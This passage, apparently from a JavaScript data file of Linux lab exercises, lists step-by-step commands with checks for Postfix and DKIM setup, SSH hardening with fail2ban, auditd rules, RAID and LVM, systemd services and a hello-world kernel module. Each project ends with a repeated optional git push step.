                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'mail-postfix-setup',
    environment: 'linux',
    description: 'Configure Postfix as an outbound SMTP relay with TLS and SPF/DKIM/DMARC alignment.',
    objective: 'Install Postfix, harden main.cf, enable TLS, and publish SPF/DKIM/DMARC.',
    steps: [
      { id: '1', title: 'Install Postfix', instruction: 'Install with the "Internet Site" preset.', summary: 'MTA install.', whyNeeded: 'Provides smtpd.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'sudo DEBIAN_FRONTEND=noninteractive apt-get install -y postfix opendkim opendkim-tools', explanation: 'MTA + DKIM signer.' } ], checkCommand: 'postconf -d | grep mail_version', expectedOutput: 'mail_version' },
      { id: '2', title: 'Configure main.cf', instruction: 'Set hostname, mydestination, restrictions.', summary: 'Core MTA policy.', whyNeeded: 'Avoid open relay.', pillarConnection: 'Security',
        commands: [
          { text: 'sudo postconf -e "myhostname = mail.example.com" "mydestination = localhost" "inet_interfaces = all" "smtpd_relay_restrictions = permit_mynetworks, permit_sasl_authenticated, reject_unauth_destination"', explanation: 'Closed relay.' }
        ], checkCommand: 'postconf myhostname', expectedOutput: 'mail.example.com' },
      { id: '3', title: 'Enable TLS', instruction: 'Point Postfix at Let\'s Encrypt certs.', summary: 'Encrypt in transit.', whyNeeded: 'Modern receivers require TLS.', pillarConnection: 'Security',
        commands: [
          { text: 'sudo postconf -e "smtpd_tls_cert_file=/etc/letsencrypt/live/mail.example.com/fullchain.pem" "smtpd_tls_key_file=/etc/letsencrypt/live/mail.example.com/privkey.pem" "smtpd_tls_security_level=may" "smtp_tls_security_level=may"', explanation: 'Opportunistic TLS.' },
          { text: 'sudo systemctl restart postfix', explanation: 'Apply.' }
        ], checkCommand: 'postconf smtpd_tls_security_level', expectedOutput: 'may' },
      { id: '4', title: 'Configure DKIM Signing', instruction: 'Set up opendkim and publish the public key.', summary: 'Cryptographic signing.', whyNeeded: 'Required by Gmail/Yahoo bulk-sender rules.', pillarConnection: 'Security',
        commands: [
          { text: 'sudo opendkim-genkey -s mail -d example.com -D /etc/opendkim/keys/example.com', explanation: 'Generate key.' },
          { text: 'sudo postconf -e "milter_default_action=accept" "smtpd_milters=inet:localhost:8891" "non_smtpd_milters=inet:localhost:8891"', explanation: 'Hook signer.' }
        ], checkCommand: 'sudo cat /etc/opendkim/keys/example.com/mail.txt | head -2', expectedOutput: 'mail._domainkey' },
      { id: '5', title: 'Send Test and Verify', instruction: 'Send a test message and check headers for spf/dkim/dmarc.', summary: 'Validate end-to-end.', whyNeeded: 'Confirm deliverability.', pillarConnection: 'Reliability',
        commands: [
          { text: 'echo "test" | mail -s "hello" -r postmaster@example.com you@gmail.com', explanation: 'Send.' },
          { text: 'sudo tail -50 /var/log/mail.log | grep -E "status=sent|dkim"', explanation: 'Inspect log.' }
        ], checkCommand: 'postconf smtpd_tls_security_level', expectedOutput: 'may' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'ssh-hardening',
    environment: 'linux',
    description: 'Harden OpenSSH against brute force and key compromise: disable root, enforce keys, restrict users, deploy fail2ban.',
    objective: 'Modify sshd_config safely, validate, and pair with fail2ban.',
    steps: [
      { id: '1', title: 'Backup sshd_config', instruction: 'Always preserve a working copy before edits.', summary: 'Safe baseline.', whyNeeded: 'Locked-out sysadmins are a meme.', pillarConnection: 'Reliability',
        commands: [ { text: 'sudo cp /etc/ssh/sshd_config /etc/ssh/sshd_config.bak', explanation: 'Backup.' } ], checkCommand: 'ls /etc/ssh/sshd_config.bak', expectedOutput: 'sshd_config.bak' },
      { id: '2', title: 'Disable Root and Passwords', instruction: 'Set PermitRootLogin no and PasswordAuthentication no.', summary: 'Keys only.', whyNeeded: 'Eliminates password brute force.', pillarConnection: 'Security',
        commands: [
          { text: 'sudo sed -i -E "s/^#?PermitRootLogin.*/PermitRootLogin no/; s/^#?PasswordAuthentication.*/PasswordAuthentication no/; s/^#?ChallengeResponseAuthentication.*/ChallengeResponseAuthentication no/" /etc/ssh/sshd_config', explanation: 'Apply hardening.' }
        ], checkCommand: 'grep -E "^PermitRootLogin|^PasswordAuthentication" /etc/ssh/sshd_config', expectedOutput: 'no' },
      { id: '3', title: 'Restrict Users and Limit Tries', instruction: 'AllowUsers and MaxAuthTries with LoginGraceTime.', summary: 'Tighter envelope.', whyNeeded: 'Reduce attack window.', pillarConnection: 'Security',
        commands: [
          { text: 'echo -e "AllowUsers admin\\nMaxAuthTries 3\\nLoginGraceTime 30" | sudo tee -a /etc/ssh/sshd_config', explanation: 'Append.' }
        ], checkCommand: 'grep AllowUsers /etc/ssh/sshd_config', expectedOutput: 'admin' },
      { id: '4', title: 'Validate and Reload', instruction: 'sshd -t before reload to avoid lockout.', summary: 'Pre-flight.', whyNeeded: 'Catches typos.', pillarConnection: 'Reliability',
        commands: [
        { text: 'sudo sshd -t', explanation: 'Test then reload. (Part 1)' },
        { text: 'sudo systemctl reload ssh', explanation: 'Test then reload. (Part 2)' }
        ], checkCommand: 'sudo sshd -t && echo OK', expectedOutput: 'OK' },
      { id: '5', title: 'Install fail2ban', instruction: 'Add automated banning for bad attempts.', summary: 'Defense in depth.', whyNeeded: 'Bots will still try.', pillarConnection: 'Security',
        commands: [
          { text: 'sudo apt-get install -y fail2ban', explanation: 'Install.' },
          { text: 'sudo tee /etc/fail2ban/jail.d/sshd.local >/dev/null <<\'EOF\'\n[sshd]\nenabled = true\nmaxretry = 3\nbantime = 1h\nfindtime = 10m\nEOF', explanation: 'SSH jail.' },
          { text: 'sudo systemctl restart fail2ban', explanation: 'Apply.' }
        ], checkCommand: 'sudo fail2ban-client status sshd', expectedOutput: 'sshd' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'process-monitor',
    environment: 'linux',
    description: 'Build a lightweight process monitor using ps, sysstat, and a systemd timer to log resource hogs.',
    objective: 'Combine sysstat + a Bash script + systemd timer for low-overhead observability.',
    steps: [
      { id: '1', title: 'Install sysstat and atop', instruction: 'Provides sar/iostat/atop telemetry.', summary: 'Telemetry agents.', whyNeeded: 'Gives historical data.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'sudo apt-get install -y sysstat atop', explanation: 'Install.' },
        { text: 'sudo sed -i "s/ENABLED=.*/ENABLED=\\"true\\"/" /etc/default/sysstat', explanation: 'Enable collection. (Part 1)' },
        { text: 'sudo systemctl restart sysstat', explanation: 'Enable collection. (Part 2)' }
        ], checkCommand: 'systemctl is-active sysstat', expectedOutput: 'active' },
      { id: '2', title: 'Write Top-Process Logger', instruction: 'Bash script logging top 5 CPU+mem consumers.', summary: 'Custom hot-list.', whyNeeded: 'Spot regressions.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'sudo tee /usr/local/bin/proc-top.sh >/dev/null <<\'EOF\'\n#!/usr/bin/env bash\nLOG=/var/log/proc-top.log\necho "=== $(date -Is) ===" >>"$LOG"\nps -eo pid,user,%cpu,%mem,comm --sort=-%cpu | head -6 >>"$LOG"\nEOF', explanation: 'Snapshot script.' }, { text: 'sudo chmod 755 /usr/local/bin/proc-top.sh', explanation: 'Executable.' } ], checkCommand: 'tail -3 /var/log/proc-top.log', expectedOutput: 'PID' },
      { id: '3', title: 'Create systemd Service', instruction: 'Oneshot unit invokes the script.', summary: 'Managed execution.', whyNeeded: 'Replaces cron with logging.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'sudo tee /etc/systemd/system/proc-top.service >/dev/null <<\'EOF\'\n[Unit]\nDescription=Snapshot top processes\n[Service]\nType=oneshot\nExecStart=/usr/local/bin/proc-top.sh\nEOF', explanation: 'Service.' } ], checkCommand: 'systemctl cat proc-top.service | head -2', expectedOutput: 'proc-top' },
      { id: '4', title: 'Create systemd Timer', instruction: 'Run every 5 minutes.', summary: 'Scheduled trigger.', whyNeeded: 'Continuous sampling.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'sudo tee /etc/systemd/system/proc-top.timer >/dev/null <<\'EOF\'\n[Unit]\nDescription=Run proc-top every 5m\n[Timer]\nOnBootSec=2min\nOnUnitActiveSec=5min\n[Install]\nWantedBy=timers.target\nEOF', explanation: 'Timer.' },
        { text: 'sudo systemctl daemon-reload', explanation: 'Activate. (Part 1)' },
        { text: 'sudo systemctl enable --now proc-top.timer', explanation: 'Activate. (Part 2)' }
        ], checkCommand: 'systemctl list-timers proc-top.timer --no-pager', expectedOutput: 'proc-top' },
      { id: '5', title: 'Review with sar/atop', instruction: 'Inspect historical CPU and memory.', summary: 'Forensics.', whyNeeded: 'Justify rightsizing.', pillarConnection: 'Cost Optimization',
        commands: [ { text: 'sar -u 1 3', explanation: 'CPU sample.' }, { text: 'sudo atop -r /var/log/atop/atop_$(date +%Y%m%d) -b 00:00 -e 23:59 2>/dev/null | head -20 || true', explanation: 'Replay day.' } ], checkCommand: 'sar -u 1 1 | tail -1', expectedOutput: 'all' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'linux-auditd',
    environment: 'linux',
    description: 'Deploy auditd with rules for sensitive files and syscalls; query with ausearch and aureport.',
    objective: 'Author persistent audit rules and validate event capture.',
    steps: [
      { id: '1', title: 'Install auditd', instruction: 'Install audit framework.', summary: 'Kernel auditing.', whyNeeded: 'Required for compliance.', pillarConnection: 'Security',
        commands: [ { text: 'sudo apt-get install -y auditd audispd-plugins', explanation: 'Install.' }, { text: 'sudo systemctl enable --now auditd', explanation: 'Enable.' } ], checkCommand: 'systemctl is-active auditd', expectedOutput: 'active' },
      { id: '2', title: 'Watch Sensitive Files', instruction: 'Add file watches for /etc/passwd, /etc/shadow, /etc/sudoers.', summary: 'File integrity.', whyNeeded: 'Detect tampering.', pillarConnection: 'Security',
        commands: [ { text: 'sudo tee /etc/audit/rules.d/identity.rules >/dev/null <<\'EOF\'\n-w /etc/passwd -p wa -k identity\n-w /etc/shadow -p wa -k identity\n-w /etc/sudoers -p wa -k identity\nEOF', explanation: 'Rules.' } ], checkCommand: 'sudo cat /etc/audit/rules.d/identity.rules | wc -l', expectedOutput: '3' },
      { id: '3', title: 'Watch Privileged Syscalls', instruction: 'Track execve and chmod by root.', summary: 'Behavioral audit.', whyNeeded: 'Spot privilege abuse.', pillarConnection: 'Security',
        commands: [ { text: 'sudo tee /etc/audit/rules.d/exec.rules >/dev/null <<\'EOF\'\n-a always,exit -F arch=b64 -S execve -F euid=0 -k root-exec\n-a always,exit -F arch=b64 -S chmod -S fchmod -k perm-mod\nEOF', explanation: 'Syscall rules.' } ], checkCommand: 'sudo cat /etc/audit/rules.d/exec.rules', expectedOutput: 'execve' },
      { id: '4', title: 'Reload Rules', instruction: 'Apply via augenrules.', summary: 'Activate.', whyNeeded: 'Rules are inert otherwise.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'sudo augenrules --load', explanation: 'Compile + load.' }, { text: 'sudo auditctl -l | head', explanation: 'List active.' } ], checkCommand: 'sudo auditctl -l | grep identity', expectedOutput: 'identity' },
      { id: '5', title: 'Query Events', instruction: 'Trigger an event and search audit log.', summary: 'Validate capture.', whyNeeded: 'Confirm rules fire.', pillarConnection: 'Reliability',
        commands: [ { text: 'sudo touch /etc/passwd', explanation: 'Touch sensitive file.' }, { text: 'sudo ausearch -k identity -ts recent | head -20', explanation: 'Find events.' }, { text: 'sudo aureport --summary', explanation: 'Summary.' } ], checkCommand: 'sudo auditctl -l | grep identity', expectedOutput: 'identity' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'raid-config',
    environment: 'linux',
    description: 'Create a software RAID 1 mirror with mdadm, persist via mdadm.conf, and simulate disk failure.',
    objective: 'Build, mount, and recover a Linux software RAID array.',
    steps: [
      { id: '1', title: 'Identify Disks', instruction: 'List block devices for the two unused disks.', summary: 'Confirm targets.', whyNeeded: 'Wrong disk = data loss.', pillarConnection: 'Reliability',
        commands: [ { text: 'lsblk -o NAME,SIZE,TYPE,MOUNTPOINT', explanation: 'Show layout.' } ], checkCommand: 'lsblk | head -5', expectedOutput: 'NAME' },
      { id: '2', title: 'Create RAID 1', instruction: 'Use mdadm to mirror two devices.', summary: 'Build array.', whyNeeded: 'Provides redundancy.', pillarConnection: 'Reliability',
        commands: [ { text: 'sudo mdadm --create /dev/md0 --level=1 --raid-devices=2 /dev/sdb /dev/sdc', explanation: 'Build mirror.' } ], checkCommand: 'cat /proc/mdstat', expectedOutput: 'md0' },
      { id: '3', title: 'Format and Mount', instruction: 'Add ext4 and mount.', summary: 'Make usable.', whyNeeded: 'Block device alone is not a filesystem.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'sudo mkfs.ext4 /dev/md0', explanation: 'Filesystem.' },
        { text: 'sudo mkdir -p /mnt/raid', explanation: 'Mount. (Part 1)' },
        { text: 'sudo mount /dev/md0 /mnt/raid', explanation: 'Mount. (Part 2)' }
        ], checkCommand: 'mount | grep md0', expectedOutput: 'md0' },
      { id: '4', title: 'Persist Configuration', instruction: 'Save to mdadm.conf and fstab.', summary: 'Survive reboot.', whyNeeded: 'Arrays must reassemble.', pillarConnection: 'Reliability',
        commands: [ { text: 'sudo mdadm --detail --scan | sudo tee -a /etc/mdadm/mdadm.conf', explanation: 'Save UUID.' }, { text: 'sudo update-initramfs -u', explanation: 'Update initramfs.' }, { text: 'echo "/dev/md0 /mnt/raid ext4 defaults 0 0" | sudo tee -a /etc/fstab', explanation: 'Mount on boot.' } ], checkCommand: 'grep md0 /etc/fstab', expectedOutput: 'md0' },
      { id: '5', title: 'Simulate Failure and Rebuild', instruction: 'Mark a disk failed, remove, re-add.', summary: 'Disaster drill.', whyNeeded: 'Practice recovery.', pillarConnection: 'Reliability',
        commands: [ { text: 'sudo mdadm /dev/md0 --fail /dev/sdc --remove /dev/sdc', explanation: 'Fail disk.' }, { text: 'sudo mdadm /dev/md0 --add /dev/sdc', explanation: 'Re-add.' }, { text: 'cat /proc/mdstat', explanation: 'Watch resync.' } ], checkCommand: 'cat /proc/mdstat', expectedOutput: 'md0' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'lvm-management',
    environment: 'linux',
    description: 'Create and grow a logical volume online with pvcreate, vgcreate, lvcreate, and resize2fs.',
    objective: 'Provision LVM and demonstrate online expansion.',
    steps: [
      { id: '1', title: 'Initialize Physical Volumes', instruction: 'pvcreate on raw disks.', summary: 'Foundation layer.', whyNeeded: 'LVM needs PVs.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'sudo pvcreate /dev/sdb /dev/sdc', explanation: 'Make PVs.' } ], checkCommand: 'sudo pvs', expectedOutput: '/dev/sdb' },
      { id: '2', title: 'Create Volume Group', instruction: 'Pool PVs into a VG.', summary: 'Storage pool.', whyNeeded: 'Allows flexible LVs.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'sudo vgcreate datavg /dev/sdb /dev/sdc', explanation: 'VG creation.' } ], checkCommand: 'sudo vgs datavg', expectedOutput: 'datavg' },
      { id: '3', title: 'Create Logical Volume', instruction: '10G LV with ext4.', summary: 'Carve out volume.', whyNeeded: 'Usable filesystem.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'sudo lvcreate -L 10G -n applv datavg', explanation: 'LV.' },
        { text: 'sudo mkfs.ext4 /dev/datavg/applv', explanation: 'Format.' },
        { text: 'sudo mkdir -p /mnt/app', explanation: 'Mount. (Part 1)' },
        { text: 'sudo mount /dev/datavg/applv /mnt/app', explanation: 'Mount. (Part 2)' }
        ], checkCommand: 'mount | grep applv', expectedOutput: 'applv' },
      { id: '4', title: 'Persist in fstab', instruction: 'Add by /dev/mapper path.', summary: 'Mount on boot.', whyNeeded: 'Otherwise disappears.', pillarConnection: 'Reliability',
        commands: [ { text: 'echo "/dev/datavg/applv /mnt/app ext4 defaults 0 2" | sudo tee -a /etc/fstab', explanation: 'fstab line.' } ], checkCommand: 'grep applv /etc/fstab', expectedOutput: 'applv' },
      { id: '5', title: 'Grow Online', instruction: 'Extend LV +5G then resize2fs.', summary: 'Online expansion.', whyNeeded: 'Avoid downtime.', pillarConnection: 'Reliability',
        commands: [ { text: 'sudo lvextend -L +5G /dev/datavg/applv', explanation: 'Grow LV.' }, { text: 'sudo resize2fs /dev/datavg/applv', explanation: 'Grow ext4.' }, { text: 'df -h /mnt/app', explanation: 'Verify.' } ], checkCommand: 'sudo lvs datavg/applv --noheadings -o lv_size', expectedOutput: '15' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'systemd-service',
    environment: 'linux',
    description: 'Author a robust systemd service unit with restart policy, security sandboxing, and journal logging.',
    objective: 'Create, enable, monitor, and harden a systemd service for an app binary.',
    steps: [
      { id: '1', title: 'Install Application Stub', instruction: 'Create a minimal long-running binary script.', summary: 'Target for the unit.', whyNeeded: 'Need something to manage.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'sudo tee /usr/local/bin/myapp >/dev/null <<\'EOF\'\n#!/usr/bin/env bash\nwhile true; do echo "[$(date -Is)] alive"; sleep 5; done\nEOF', explanation: 'Loop process.' }, { text: 'sudo chmod 755 /usr/local/bin/myapp', explanation: 'Executable.' } ], checkCommand: 'ls /usr/local/bin/myapp', expectedOutput: 'myapp' },
      { id: '2', title: 'Create Service Unit', instruction: 'Write /etc/systemd/system/myapp.service.', summary: 'Process supervision.', whyNeeded: 'Replaces nohup/screen.', pillarConnection: 'Reliability',
        commands: [ { text: 'sudo tee /etc/systemd/system/myapp.service >/dev/null <<\'EOF\'\n[Unit]\nDescription=My App\nAfter=network-online.target\nWants=network-online.target\n[Service]\nType=simple\nExecStart=/usr/local/bin/myapp\nRestart=on-failure\nRestartSec=5s\nUser=nobody\nNoNewPrivileges=yes\nProtectSystem=strict\nProtectHome=yes\nPrivateTmp=yes\n[Install]\nWantedBy=multi-user.target\nEOF', explanation: 'Hardened unit.' } ], checkCommand: 'systemctl cat myapp.service | head -3', expectedOutput: 'myapp' },
      { id: '3', title: 'Enable and Start', instruction: 'daemon-reload + enable + start.', summary: 'Activate service.', whyNeeded: 'Make it persist.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'sudo systemctl daemon-reload', explanation: 'Activate. (Part 1)' },
        { text: 'sudo systemctl enable --now myapp', explanation: 'Activate. (Part 2)' }
        ], checkCommand: 'systemctl is-active myapp', expectedOutput: 'active' },
      { id: '4', title: 'Inspect Logs', instruction: 'Use journalctl follow mode.', summary: 'Live log stream.', whyNeeded: 'Verify behavior.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'journalctl -u myapp -n 10 --no-pager', explanation: 'Last 10 lines.' } ], checkCommand: 'journalctl -u myapp -n 1 --no-pager', expectedOutput: 'alive' },
      { id: '5', title: 'Test Restart Policy', instruction: 'Kill the process and confirm respawn.', summary: 'Validate self-healing.', whyNeeded: 'Restart=on-failure must work.', pillarConnection: 'Reliability',
        commands: [
        { text: 'sudo systemctl kill -s KILL myapp', explanation: 'Send SIGKILL.' },
        { text: 'sleep 6', explanation: 'Confirm restart. (Part 1)' },
        { text: 'systemctl is-active myapp', explanation: 'Confirm restart. (Part 2)' }
        ], checkCommand: 'systemctl is-active myapp', expectedOutput: 'active' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'kernel-module',
    environment: 'linux',
    description: 'Build a "Hello World" Linux kernel module from source, load it, observe in dmesg, and unload.',
    objective: 'Understand module_init/module_exit, kbuild, insmod, and rmmod.',
    steps: [
      { id: '1', title: 'Install Build Headers', instruction: 'Kernel headers and build-essential.', summary: 'Compile prereqs.', whyNeeded: 'Modules build against running kernel.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'sudo apt-get install -y build-essential linux-headers-$(uname -r)', explanation: 'Install.' } ], checkCommand: 'ls /lib/modules/$(uname -r)/build/Makefile', expectedOutput: 'Makefile' },
      { id: '2', title: 'Write Module Source', instruction: 'Create hello.c with init/exit.', summary: 'Module skeleton.', whyNeeded: 'Required entry points.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'mkdir -p ~/hello', explanation: 'Source. (Part 1)' },
        { text: 'cd ~/hello', explanation: 'Source. (Part 2)' },
        { text: 'cat >hello.c <<\'EOF\'\n#include <linux/module.h>\n#include <linux/kernel.h>\nstatic int __init hello_init(void){ printk(KERN_INFO "hello: loaded\\n"); return 0; }\nstatic void __exit hello_exit(void){ printk(KERN_INFO "hello: unloaded\\n"); }\nmodule_init(hello_init);\nmodule_exit(hello_exit);\nMODULE_LICENSE("GPL");\nEOF', explanation: 'Source. (Part 3)' }
        ], checkCommand: 'ls ~/hello/hello.c', expectedOutput: 'hello.c' },
      { id: '3', title: 'Write Makefile', instruction: 'kbuild-style Makefile.', summary: 'Out-of-tree build.', whyNeeded: 'Kernel build system.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'cat > ~/hello/Makefile <<\'EOF\'\nobj-m += hello.o\nall:\n\tmake -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules\nclean:\n\tmake -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean\nEOF', explanation: 'Makefile.' } ], checkCommand: 'grep obj-m ~/hello/Makefile', expectedOutput: 'hello.o' },
      { id: '4', title: 'Build the Module', instruction: 'Run make to produce hello.ko.', summary: 'Compile.', whyNeeded: 'Need binary module.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'cd ~/hello', explanation: 'Build. (Part 1)' },
        { text: 'make', explanation: 'Build. (Part 2)' }
        ], checkCommand: 'ls ~/hello/hello.ko', expectedOutput: 'hello.ko' },
      { id: '5', title: 'Load and Unload', instruction: 'insmod, lsmod, dmesg, rmmod.', summary: 'Lifecycle.', whyNeeded: 'Validate functionality.', pillarConnection: 'Reliability',
        commands: [
        { text: 'sudo insmod ~/hello/hello.ko', explanation: 'Load. (Part 1)' },
        { text: 'lsmod | grep hello', explanation: 'Load. (Part 2)' },
        { text: 'sudo dmesg | tail -3', explanation: 'See message.' },
        { text: 'sudo rmmod hello', explanation: 'Unload. (Part 1)' },
        { text: 'sudo dmesg | tail -2', explanation: 'Unload. (Part 2)' }
        ], checkCommand: 'lsmod | grep hello', expectedOutput: 'hello' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
